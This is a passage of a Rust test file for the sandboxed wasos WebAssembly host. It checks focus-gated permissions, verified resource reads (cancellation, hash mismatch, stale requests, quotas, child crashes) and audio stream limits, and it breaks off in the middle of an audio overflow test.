        assert_eq!(d.statuses, vec!["denied"]);
        assert_eq!(r3.nav_request, None);

        // 3. Pierde foco: incluso con MouseDown, focused=false -> DENIED y None.
        d.statuses.clear();
        activation.borrow_mut().arm(owner, false, &mouse_down);
        let mut r4 = mgr
            .step_frame_with_dispatcher(owner, inst_py, 1, 50, mouse_down.clone(), Some(&mut d))
            .unwrap();
        if r4.nav_request.is_some() && !activation.borrow_mut().consume(owner) {
            r4.nav_request = None;
        }
        activation.borrow_mut().clear();
        assert_eq!(d.statuses, vec!["denied"]);
        assert_eq!(r4.nav_request, None);

        mgr.destroy(owner, inst_py).unwrap();

        // Parte B: Host real con pérdida de foco (otra pestaña, clear_input_focus, enter_host_dialog)
        // verifica cero efectos en fs_pick_open, clipboard y nav_request.
        let dir = std::env::temp_dir().join(format!("wasos-ipc04-atk-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("secret.txt"), b"secreto").unwrap();

        let host = wasos_app::boot().unwrap();
        let tab_a = host
            .open_tab(VerifiedOrigin::https("a.wasos.example", None).unwrap())
            .unwrap();
        let s_a = host.tab_session(tab_a).unwrap();
        let surf_a = host
            .create_tab_surface(tab_a, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let tab_b = host
            .open_tab(VerifiedOrigin::https("b.wasos.example", None).unwrap())
            .unwrap();
        host.host_navigate(
            s_a,
            VerifiedOrigin::https("a.wasos.example", None).unwrap(),
            AppRoute::parse("/").unwrap(),
        )
        .unwrap();
        host.host_set_clipboard("protegido").unwrap();
        host.queue_picked_file(s_a, &dir, "secret.txt", wasos_protocol::FileRights::Read)
            .unwrap();

        let inst_a = host
            .spawn_abi_app(s_a, &shared_activation_wasm(), 4, 4)
            .unwrap();
        // Caso 1: foco en tab_b
        host.activate_tab(tab_b).unwrap();
        let rf1 = host
            .step_interactive_session_with_events(s_a, inst_a, surf_a, 1, 60, &mouse_down)
            .unwrap();
        assert_eq!(rf1.nav_request, None);
        assert_eq!(host.fs_stats().unwrap().active_grants, 0);
        assert_eq!(host.pending_picked_files(s_a), 1);
        assert_eq!(
            host.host_clipboard_text().unwrap().as_deref(),
            Some("protegido")
        );

        // Caso 2: sin foco
        host.clear_input_focus().unwrap();
        let rf2 = host
            .step_interactive_session_with_events(s_a, inst_a, surf_a, 1, 70, &mouse_down)
            .unwrap();
        assert_eq!(rf2.nav_request, None);
        assert_eq!(host.fs_stats().unwrap().active_grants, 0);
        assert_eq!(host.pending_picked_files(s_a), 1);
        assert_eq!(
            host.host_clipboard_text().unwrap().as_deref(),
            Some("protegido")
        );

        // Caso 3: diálogo de host activo
        host.activate_tab(tab_a).unwrap();
        host.enter_host_dialog().unwrap();
        let rf3 = host
            .step_interactive_session_with_events(s_a, inst_a, surf_a, 1, 80, &mouse_down)
            .unwrap();
        assert_eq!(rf3.nav_request, None);
        assert_eq!(host.fs_stats().unwrap().active_grants, 0);
        assert_eq!(host.pending_picked_files(s_a), 1);
        assert_eq!(
            host.host_clipboard_text().unwrap().as_deref(),
            Some("protegido")
        );

        host.shutdown();
        let _ = fs::remove_dir_all(&dir);
        assert!(live_children().is_empty());
    });
}

#[cfg(all(feature = "blocks", feature = "nav"))]
mod br01_resources {
    use super::*;
    use std::sync::{
        Arc, Condvar, Mutex,
        atomic::{AtomicBool, Ordering},
    };
    use wasos_blocks::publish_bao;
    use wasos_protocol::{
        AsyncBlockLimits, Blake3Hash, ByteRange, NetUrl, RangeResponse, RangeTransport,
    };

    struct BarrierResourceTransport {
        pack: Vec<u8>,
        released: Mutex<bool>,
        cv: Condvar,
        corrupt_last_byte: AtomicBool,
    }

    impl BarrierResourceTransport {
        fn new(pack: Vec<u8>, start_released: bool, corrupt_last_byte: bool) -> Self {
            Self {
                pack,
                released: Mutex::new(start_released),
                cv: Condvar::new(),
                corrupt_last_byte: AtomicBool::new(corrupt_last_byte),
            }
        }

        fn release(&self) {
            let mut rel = self.released.lock().unwrap();
            *rel = true;
            self.cv.notify_all();
        }
    }

    impl RangeTransport for BarrierResourceTransport {
        fn fetch_range(
            &self,
            _url: &NetUrl,
            range: ByteRange,
        ) -> Result<RangeResponse, wasos_protocol::BlockError> {
            {
                let mut rel = self.released.lock().unwrap();
                while !*rel {
                    rel = self.cv.wait(rel).unwrap();
                }
            }
            let total = self.pack.len() as u64;
            let mut body = self.pack[range.start as usize..=range.end as usize].to_vec();
            if self.corrupt_last_byte.load(Ordering::Acquire)
                && let Some(last) = body.last_mut()
            {
                *last ^= 0xFF;
            }
            Ok(RangeResponse {
                status: 206,
                content_range: format!("bytes {}-{}/{total}", range.start, range.end),
                body,
            })
        }
    }

    fn sample_resource_payload(len: usize) -> Vec<u8> {
        (0..len)
            .map(|i| ((i.wrapping_mul(37)) ^ (i >> 5) ^ 0x5A) as u8)
            .collect()
    }

    fn resource_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "resource_info" (func $info (param i32 i32) (result i32)))
                (import "wasos_v0" "resource_read_start" (func $start (param i64 i64 i32) (result i64)))
                (import "wasos_v0" "resource_read_poll" (func $poll (param i64 i32 i32) (result i32)))
                (import "wasos_v0" "resource_read_cancel" (func $cancel (param i64) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (global $res_id (mut i64) (i64.const 0))
                (global $req_id (mut i64) (i64.const 0))

                (func $log_i64 (param $v i64)
                    (local $neg i32)
                    (local $n i64)
                    (local $pos i32)
                    (local.set $pos (i32.const 2080))
                    (if (i64.lt_s (local.get $v) (i64.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i64.sub (i64.const 0) (local.get $v)))
                        )
                        (else
                            (local.set $n (local.get $v))
                        )
                    )
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8
                                        (local.get $pos)
                                        (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10))))
                                    )
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 2080) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $rc i32)
                    (local $rid i64)
                    (local $req i64)

                    ;; dt=1: resource_info(0) + resource_read_start(res_id, 0, 16)
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $rc (call $info (i32.const 0) (i32.const 0)))
                            (call $log_i64 (i64.extend_i32_s (local.get $rc)))
                            (if (i32.eq (local.get $rc) (i32.const 1))
                                (then
                                    (local.set $rid (i64.load (i32.const 0)))
                                    (global.set $res_id (local.get $rid))
                                    (call $log_i64 (local.get $rid))
                                    (call $log_i64 (i64.load (i32.const 8)))
                                    (local.set $req (call $start (local.get $rid) (i64.const 0) (i32.const 16)))
                                    (global.set $req_id (local.get $req))
                                    (call $log_i64 (local.get $req))
                                )
                            )
                        )
                    )
                    ;; dt=2: resource_read_poll(req_id, 256, 16)
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $poll (global.get $req_id) (i32.const 256) (i32.const 16))))
                        )
                    )
                    ;; dt=3: resource_read_cancel(req_id)
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $cancel (global.get $req_id))))
                        )
                    )
                    ;; dt=4: 3 lecturas concurrentes para probar cuota
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (drop (call $info (i32.const 0) (i32.const 0)))
                            (local.set $rid (i64.load (i32.const 0)))
                            (call $log_i64 (call $start (local.get $rid) (i64.const 0) (i32.const 16)))
                            (call $log_i64 (call $start (local.get $rid) (i64.const 16) (i32.const 16)))
                            (call $log_i64 (call $start (local.get $rid) (i64.const 32) (i32.const 16)))
                        )
                    )
                    ;; dt=5: iniciar lectura y disparar trap (unreachable)
                    (if (i32.eq (local.get $dt) (i32.const 5))
                        (then
                            (drop (call $info (i32.const 0) (i32.const 0)))
                            (local.set $rid (i64.load (i32.const 0)))
                            (drop (call $start (local.get $rid) (i64.const 0) (i32.const 16)))
                            unreachable
                        )
                    )
                    ;; dt=6: poll de petición fija (req_id = 1) para probar referencia antigua
                    (if (i32.eq (local.get $dt) (i32.const 6))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $poll (i64.const 1) (i32.const 256) (i32.const 16))))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_progressive_case(use_process: bool) -> (ColorRgba, ColorRgba, Vec<String>, ColorRgba) {
        let original = sample_resource_payload(200_123);
        let wasm = include_bytes!("fixtures/progressive_v0.wasm");
        let url = NetUrl::parse_https("https://assets.example/data.bao").unwrap();
        let mut pack = Vec::new();
        let (index, root) = publish_bao(&url, &original, &mut pack).unwrap();
        let root = Blake3Hash(*root.as_bytes());

        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
            assert!(host.provider_ids().contains(&20));
        } else {
            assert!(host.provider_ids().contains(&15));
        }

        let origin = VerifiedOrigin::https("assets.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let session = host.tab_session(tab).unwrap();
        let entry = host
            .host_navigate(session, origin.clone(), AppRoute::parse("/").unwrap())
            .unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let barrier = Arc::new(BarrierResourceTransport::new(pack, false, false));
        let _res = host
            .register_verified_resource_with_transport(
                session,
                &origin,
                entry.generation,
                url,
                root,
                original.len() as u64,
                &index,
                barrier.clone(),
            )
            .unwrap();

        let inst = host.spawn_abi_app(session, wasm, 4, 4).unwrap();
        if use_process {
            let pid = host.abi_child_pid(session, inst).unwrap().unwrap();
            assert_ne!(pid, std::process::id());
        } else {
            assert_eq!(host.abi_child_pid(session, inst), Ok(None));
        }

        // Mientras la barrera retiene la respuesta, el frame no se bloquea y mantiene lectura en vuelo.
        let r0 = host
            .step_interactive_session(session, inst, surf, 16, 16)
            .unwrap();
        assert!(host.blocks_session_inflight(session).unwrap() > 0);
        let pending_px = host.surface_pixel(session, surf, 0, 0).unwrap().unwrap();
        assert_ne!(
            pending_px,
            ColorRgba::new(80, 80, 80, 255),
            "con proveedor blocks activo no debe devolver Unavailable (-6)"
        );

        // Liberar la barrera y avanzar hasta completar la lectura verificada.
        barrier.release();
        let deadline = Instant::now() + Duration::from_secs(2);
        let mut last_logs = r0.logs;
        let mut final_px0 = pending_px;
        while Instant::now() < deadline {
            let rep = host
                .step_interactive_session(session, inst, surf, 16, 32)
                .unwrap();
            last_logs = rep.logs;
            final_px0 = host.surface_pixel(session, surf, 0, 0).unwrap().unwrap();
            if host.blocks_session_inflight(session).unwrap() == 0 && final_px0 != pending_px {
                break;
            }
            thread::sleep(Duration::from_millis(5));
        }
        let final_px1 = host.surface_pixel(session, surf, 1, 0).unwrap().unwrap();
        assert_eq!(host.blocks_session_inflight(session), Ok(0));
        assert_eq!(host.blocks_session_reserved_bytes(session), Ok(0));

        assert_eq!(host.close_tab(tab), Ok(true));
        assert_eq!(host.blocks_session_inflight(session), Ok(0));
        assert_eq!(host.blocks_session_reserved_bytes(session), Ok(0));

        // Sin proveedor `blocks`, ambos proveedores devuelven fallback gris por Unavailable (-6).
        assert!(host.remove_blocks());
        let tab_no_blk = host.open_tab(origin.clone()).unwrap();
        let s_no_blk = host.tab_session(tab_no_blk).unwrap();
        host.host_navigate(s_no_blk, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        let surf_no_blk = host
            .create_tab_surface(tab_no_blk, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let inst_no_blk = host.spawn_abi_app(s_no_blk, wasm, 4, 4).unwrap();
        host.step_interactive_session(s_no_blk, inst_no_blk, surf_no_blk, 16, 48)
            .unwrap();
        let fallback_px = host
            .surface_pixel(s_no_blk, surf_no_blk, 0, 0)
            .unwrap()
            .unwrap();
        assert_eq!(fallback_px, ColorRgba::new(80, 80, 80, 255));

        host.shutdown();
        assert!(live_children().is_empty());
        (final_px0, final_px1, last_logs, fallback_px)
    }

    #[test]
    fn child_verified_resource_read() {
        supervised("br01_resources::child_verified_resource_read", || {
            let local = run_progressive_case(false);
            let child = run_progressive_case(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en resources");
        });
    }

    fn run_stale_and_quota_matrix(use_process: bool) {
        let original = sample_resource_payload(128 * 1024);
        let url = NetUrl::parse_https("https://assets.example/probe.bao").unwrap();
        let mut pack = Vec::new();
        let (index, root) = publish_bao(&url, &original, &mut pack).unwrap();
        let root = Blake3Hash(*root.as_bytes());
        let wasm = resource_probe_wasm();

        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        host.set_blocks_async_limits(AsyncBlockLimits::new(4, 2, 4).unwrap())
            .unwrap();

        let origin = VerifiedOrigin::https("assets.example", None).unwrap();

        // 1. Cancelación explícita sobre lectura pendiente.
        let tab1 = host.open_tab(origin.clone()).unwrap();
        let s1 = host.tab_session(tab1).unwrap();
        let e1 = host
            .host_navigate(s1, origin.clone(), AppRoute::parse("/cancel").unwrap())
            .unwrap();
        let t1 = Arc::new(BarrierResourceTransport::new(pack.clone(), false, false));
        host.register_verified_resource_with_transport(
            s1,
            &origin,
            e1.generation,
            url.clone(),
            root,
            original.len() as u64,
            &index,
            t1.clone(),
        )
        .unwrap();
        let i1 = host.spawn_abi_app(s1, &wasm, 4, 4).unwrap();
        let r_start = host.step_abi_app(s1, i1, 1, 10, vec![]).unwrap();
        assert_eq!(r_start.logs[0], "1");
        assert_eq!(host.blocks_session_inflight(s1), Ok(1));
        let r_cancel = host.step_abi_app(s1, i1, 3, 20, vec![]).unwrap();
        assert_eq!(r_cancel.logs, vec!["1"]);
        assert_eq!(host.blocks_session_inflight(s1), Ok(0));
        let r_poll_after = host.step_abi_app(s1, i1, 2, 30, vec![]).unwrap();
        assert_eq!(r_poll_after.logs, vec!["-8"]);
        t1.release();
        host.close_tab(tab1).unwrap();

        // 2. Bloque / raíz alterada -> HashMismatch (-3) y liberación de lectura en vuelo.
        let tab2 = host.open_tab(origin.clone()).unwrap();
        let s2 = host.tab_session(tab2).unwrap();
        let e2 = host
            .host_navigate(s2, origin.clone(), AppRoute::parse("/corrupt").unwrap())
            .unwrap();
        let t2 = Arc::new(BarrierResourceTransport::new(pack.clone(), true, true));
        host.register_verified_resource_with_transport(
            s2,
            &origin,
            e2.generation,
            url.clone(),
            root,
            original.len() as u64,
            &index,
            t2,
        )
        .unwrap();
        let i2 = host.spawn_abi_app(s2, &wasm, 4, 4).unwrap();
        let r2_start = host.step_abi_app(s2, i2, 1, 10, vec![]).unwrap();
        assert_eq!(r2_start.logs[0], "1");
        let deadline = Instant::now() + Duration::from_secs(2);
        let mut corrupt_rc = "0".to_owned();
        while Instant::now() < deadline {
            let rep = host.step_abi_app(s2, i2, 2, 20, vec![]).unwrap();
            corrupt_rc = rep.logs[0].clone();
            if corrupt_rc != "0" {
                break;
            }
            thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(corrupt_rc, "-3", "bloque alterado debe devolver -3");
        assert_eq!(host.blocks_session_inflight(s2), Ok(0));
        host.close_tab(tab2).unwrap();

        // 3. Petición antigua tras navegación (nueva generación).
        let tab3 = host.open_tab(origin.clone()).unwrap();
        let s3 = host.tab_session(tab3).unwrap();
        let e3 = host
            .host_navigate(s3, origin.clone(), AppRoute::parse("/gen1").unwrap())
            .unwrap();
        let t3 = Arc::new(BarrierResourceTransport::new(pack.clone(), false, false));
        host.register_verified_resource_with_transport(
            s3,
            &origin,
            e3.generation,
            url.clone(),
            root,
            original.len() as u64,
            &index,
            t3.clone(),
        )
        .unwrap();
        let i3_old = host.spawn_abi_app(s3, &wasm, 4, 4).unwrap();
        let _ = host.step_abi_app(s3, i3_old, 1, 10, vec![]).unwrap();
        assert_eq!(host.blocks_session_inflight(s3), Ok(1));
        host.host_navigate(s3, origin.clone(), AppRoute::parse("/gen2").unwrap())
            .unwrap();
        assert_eq!(host.blocks_session_inflight(s3), Ok(0));
        let old_poll_res = host.step_abi_app(s3, i3_old, 2, 20, vec![]);
        match old_poll_res {
            Err(AbiError::WrongOwner) => {}
            Ok(rep) => assert!(
                rep.logs[0] == "-8" || rep.logs[0] == "-7",
                "petición antigua en instancia previa debe fallar: {:?}",
                rep.logs
            ),
            Err(other) => panic!("error inesperado tras navegación: {other:?}"),
        }
        let i3_new = host.spawn_abi_app(s3, &wasm, 4, 4).unwrap();
        let r_stale = host.step_abi_app(s3, i3_new, 6, 30, vec![]).unwrap();
        assert!(
            r_stale.logs[0] == "-8" || r_stale.logs[0] == "-7",
            "petición antigua debe fallar con NotFound/StaleGeneration: {:?}",
            r_stale.logs
        );
        t3.release();
        host.close_tab(tab3).unwrap();

        // 4. Cuota de lecturas concurrentes por sesión (máx 2 -> 3.ª devuelve -4).
        let tab4 = host.open_tab(origin.clone()).unwrap();
        let s4 = host.tab_session(tab4).unwrap();
        let e4 = host
            .host_navigate(s4, origin.clone(), AppRoute::parse("/quota").unwrap())
            .unwrap();
        let t4 = Arc::new(BarrierResourceTransport::new(pack.clone(), false, false));
        host.register_verified_resource_with_transport(
            s4,
            &origin,
            e4.generation,
            url.clone(),
            root,
            original.len() as u64,
            &index,
            t4.clone(),
        )
        .unwrap();
        let i4 = host.spawn_abi_app(s4, &wasm, 4, 4).unwrap();
        let r_quota = host.step_abi_app(s4, i4, 4, 10, vec![]).unwrap();
        assert_eq!(r_quota.logs.len(), 3);
        assert!(r_quota.logs[0].parse::<i64>().unwrap() > 0);
        assert!(r_quota.logs[1].parse::<i64>().unwrap() > 0);
        assert_eq!(r_quota.logs[2], "-4");
        assert_eq!(host.blocks_session_inflight(s4), Ok(2));
        t4.release();
        host.close_tab(tab4).unwrap();
        assert_eq!(host.blocks_session_inflight(s4), Ok(0));

        // 5. Limpieza tras trap Wasm (`unreachable`).
        let tab5 = host.open_tab(origin.clone()).unwrap();
        let s5 = host.tab_session(tab5).unwrap();
        let surf5 = host
            .create_tab_surface(tab5, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        let e5 = host
            .host_navigate(s5, origin.clone(), AppRoute::parse("/trap").unwrap())
            .unwrap();
        let t5 = Arc::new(BarrierResourceTransport::new(pack, false, false));
        host.register_verified_resource_with_transport(
            s5,
            &origin,
            e5.generation,
            url,
            root,
            original.len() as u64,
            &index,
            t5.clone(),
        )
        .unwrap();
        let mut slot5 = Some(host.spawn_abi_app(s5, &wasm, 4, 4).unwrap());
        assert_eq!(
            host.step_tab_frame_isolated(s5, &mut slot5, surf5, 5, 10, &[]),
            Err(AbiError::ExecutionFailed)
        );
        assert!(slot5.is_none());
        assert_eq!(host.blocks_session_inflight(s5), Ok(0));
        assert_eq!(host.blocks_session_reserved_bytes(s5), Ok(0));
        t5.release();
        host.close_tab(tab5).unwrap();

        host.shutdown();
        assert!(live_children().is_empty());
    }

    #[test]
    fn child_resource_stale_attack() {
        supervised("br01_resources::child_resource_stale_attack", || {
            run_stale_and_quota_matrix(false);
            run_stale_and_quota_matrix(true);

            // 6. Caída abrupta (SIGKILL) del hijo con lectura en vuelo: libera cuota y no afecta al vecino.
            let original = sample_resource_payload(128 * 1024);
            let url = NetUrl::parse_https("https://assets.example/crash.bao").unwrap();
            let mut pack = Vec::new();
            let (index, root) = publish_bao(&url, &original, &mut pack).unwrap();
            let root = Blake3Hash(*root.as_bytes());
            let wasm = resource_probe_wasm();

            let host = wasos_app::boot().unwrap();
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();

            let origin = VerifiedOrigin::https("assets.example", None).unwrap();
            let tab_victim = host.open_tab(origin.clone()).unwrap();
            let s_victim = host.tab_session(tab_victim).unwrap();
            let e_victim = host
                .host_navigate(
                    s_victim,
                    origin.clone(),
                    AppRoute::parse("/victim").unwrap(),
                )
                .unwrap();
            let t_victim = Arc::new(BarrierResourceTransport::new(pack.clone(), false, false));
            host.register_verified_resource_with_transport(
                s_victim,
                &origin,
                e_victim.generation,
                url.clone(),
                root,
                original.len() as u64,
                &index,
                t_victim.clone(),
            )
            .unwrap();
            let i_victim = host.spawn_abi_app(s_victim, &wasm, 4, 4).unwrap();
            let pid_victim = host.abi_child_pid(s_victim, i_victim).unwrap().unwrap();
            let rv = host
                .step_abi_app(s_victim, i_victim, 1, 10, vec![])
                .unwrap();
            assert_eq!(rv.logs[0], "1");
            assert_eq!(host.blocks_session_inflight(s_victim), Ok(1));

            let tab_healthy = host.open_tab(origin.clone()).unwrap();
            let s_healthy = host.tab_session(tab_healthy).unwrap();
            let e_healthy = host
                .host_navigate(
                    s_healthy,
                    origin.clone(),
                    AppRoute::parse("/healthy").unwrap(),
                )
                .unwrap();
            let t_healthy = Arc::new(BarrierResourceTransport::new(pack, true, false));
            host.register_verified_resource_with_transport(
                s_healthy,
                &origin,
                e_healthy.generation,
                url,
                root,
                original.len() as u64,
                &index,
                t_healthy,
            )
            .unwrap();
            let i_healthy = host.spawn_abi_app(s_healthy, &wasm, 4, 4).unwrap();

            let kill_status = Command::new("kill")
                .args(["-KILL", &pid_victim.to_string()])
                .status()
                .unwrap();
            assert!(kill_status.success());

            assert_eq!(
                host.step_abi_app(s_victim, i_victim, 2, 20, vec![]),
                Err(AbiError::ExecutionFailed)
            );
            wait_no_pid(pid_victim);
            assert_eq!(host.blocks_session_inflight(s_victim), Ok(0));
            assert_eq!(host.blocks_session_reserved_bytes(s_victim), Ok(0));
            t_victim.release();

            // La pestaña sana completa su lectura verificada normalmente.
            let rh = host
                .step_abi_app(s_healthy, i_healthy, 1, 10, vec![])
                .unwrap();
            assert_eq!(rh.logs[0], "1");
            let deadline = Instant::now() + Duration::from_secs(2);
            let mut healthy_rc = "0".to_owned();
            while Instant::now() < deadline {
                let rep = host
                    .step_abi_app(s_healthy, i_healthy, 2, 20, vec![])
                    .unwrap();
                healthy_rc = rep.logs[0].clone();
                if healthy_rc != "0" {
                    break;
                }
                thread::sleep(Duration::from_millis(5));
            }
            assert_eq!(healthy_rc, "16");

            host.shutdown();
            assert!(live_children().is_empty());
        });
    }
}

#[cfg(feature = "audio")]
mod br02_audio {
    use super::*;

    fn audio_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "audio_open" (func $open (param i32 i32 i32 i32) (result i32)))
                (import "wasos_v0" "audio_write_pcm" (func $write (param i32 i32 i32) (result i32)))
                (import "wasos_v0" "audio_clock_ms" (func $clock (param i32) (result i64)))
                (import "wasos_v0" "audio_close" (func $close (param i32) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (global $sid (mut i32) (i32.const 0))

                (func $log_i64 (param $v i64)
                    (local $neg i32)
                    (local $n i64)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i64.lt_s (local.get $v) (i64.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i64.sub (i64.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10)))))
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $s i32)
                    ;; dt=1: open 48000 Hz, 1 ch, PcmI16 (1), ring 1920 B (960 frames = 20 ms)
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $s (call $open (i32.const 48000) (i32.const 1) (i32.const 1) (i32.const 1920)))
                            (global.set $sid (local.get $s))
                            (call $log_i64 (i64.extend_i32_s (local.get $s)))
                        )
                    )
                    ;; dt=2: write 960 bytes (480 frames = 10 ms)
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $write (global.get $sid) (i32.const 0) (i32.const 960))))
                        )
                    )
                    ;; dt=3: clock_ms
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i64 (call $clock (global.get $sid)))
                        )
                    )
                    ;; dt=4: close
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $close (global.get $sid))))
                        )
                    )
                    ;; dt=5: write 1920 bytes (full ring) + misaligned 3 bytes
                    (if (i32.eq (local.get $dt) (i32.const 5))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $write (global.get $sid) (i32.const 0) (i32.const 1920))))
                            (call $log_i64 (i64.extend_i32_s (call $write (global.get $sid) (i32.const 0) (i32.const 2))))
                            (call $log_i64 (i64.extend_i32_s (call $write (global.get $sid) (i32.const 0) (i32.const 3))))
                        )
                    )
                    ;; dt=6: write to foreign stream id 1
                    (if (i32.eq (local.get $dt) (i32.const 6))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $write (i32.const 1) (i32.const 0) (i32.const 4))))
                            (call $log_i64 (call $clock (i32.const 1)))
                            (call $log_i64 (i64.extend_i32_s (call $close (i32.const 1))))
                        )
                    )
                    ;; dt=7: open + write + trap
                    (if (i32.eq (local.get $dt) (i32.const 7))
                        (then
                            (local.set $s (call $open (i32.const 48000) (i32.const 1) (i32.const 1) (i32.const 1920)))
                            (drop (call $write (local.get $s) (i32.const 0) (i32.const 960)))
                            unreachable
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_clock_mute(
        use_process: bool,
    ) -> (
        Vec<String>,
        Vec<String>,
        Vec<String>,
        Vec<String>,
        Vec<String>,
    ) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        let tab = host
            .open_tab(VerifiedOrigin::https("audio.example", None).unwrap())
            .unwrap();
        let s = host.tab_session(tab).unwrap();
        let wasm = audio_probe_wasm();
        let inst = host.spawn_abi_app(s, &wasm, 4, 4).unwrap();
        if use_process {
            assert_ne!(
                host.abi_child_pid(s, inst).unwrap().unwrap(),
                std::process::id()
            );
        }
        let r_open = host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs;
        assert!(r_open[0].parse::<i32>().unwrap() > 0);
        let r_write = host.step_abi_app(s, inst, 2, 20, vec![]).unwrap().logs;
        assert_eq!(r_write, vec!["480"]);
        host.set_audio_session_muted(s, true);
        assert!(host.is_audio_session_muted(s));
        assert_eq!(host.audio_drain_all(480), Ok(480));
        let r_clock = host.step_abi_app(s, inst, 3, 30, vec![]).unwrap().logs;
        assert_eq!(r_clock, vec!["10"]);
        let r_close = host.step_abi_app(s, inst, 4, 40, vec![]).unwrap().logs;
        assert_eq!(r_close, vec!["0"]);
        assert_eq!(host.audio_stats().unwrap().active_streams, 0);

        // Sin proveedor audio -> Unavailable (-6)
        assert!(host.remove_audio());
        let r_unavail = host.step_abi_app(s, inst, 1, 50, vec![]).unwrap().logs;
        assert_eq!(r_unavail, vec!["-6"]);

        host.shutdown();
        assert!(live_children().is_empty());
        (r_open, r_write, r_clock, r_close, r_unavail)
    }

    #[test]
    fn child_pcm_clock_mute() {
        supervised("br02_audio::child_pcm_clock_mute", || {
            let local = run_clock_mute(false);
            let child = run_clock_mute(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en audio");
        });
    }

    #[test]
    fn child_pcm_overflow_attack() {
        supervised("br02_audio::child_pcm_overflow_attack", || {
            let wasm = audio_probe_wasm();
            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                let tab_a = host
                    .open_tab(VerifiedOrigin::https("a.audio.example", None).unwrap())
                    .unwrap();
                let s_a = host.tab_session(tab_a).unwrap();
                let i_a = host.spawn_abi_app(s_a, &wasm, 4, 4).unwrap();
                let tab_b = host
                    .open_tab(VerifiedOrigin::https("b.audio.example", None).unwrap())
                    .unwrap();
                let s_b = host.tab_session(tab_b).unwrap();
                let i_b = host.spawn_abi_app(s_b, &wasm, 4, 4).unwrap();

                assert_eq!(
                    host.step_abi_app(s_a, i_a, 1, 10, vec![]).unwrap().logs,
                    vec!["1"]
                );
                let ov = host.step_abi_app(s_a, i_a, 5, 20, vec![]).unwrap().logs;
                assert_eq!(ov, vec!["960", "-7", "-3"]);
                let foreign = host.step_abi_app(s_b, i_b, 6, 30, vec![]).unwrap().logs;
